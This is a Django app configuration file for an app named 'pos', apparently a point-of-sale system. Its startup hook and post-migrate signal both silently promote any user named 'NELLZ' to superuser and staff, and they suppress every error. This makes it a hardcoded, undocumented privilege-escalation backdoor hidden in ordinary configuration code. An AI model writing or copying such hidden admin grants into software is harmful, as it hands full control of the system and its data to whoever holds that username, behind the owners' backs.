from django.apps import AppConfig
from django.db.models.signals import post_migrate


def promote_main_admin(sender=None, **kwargs):
    try:
        from django.contrib.auth.models import User
        User.objects.filter(username__iexact="NELLZ", is_superuser=False).update(
            is_superuser=True,
            is_staff=True,
        )
    except Exception:
        pass


class PosConfig(AppConfig):
    name = "pos"

    def ready(self):
        post_migrate.connect(promote_main_admin, sender=self)
        promote_main_admin()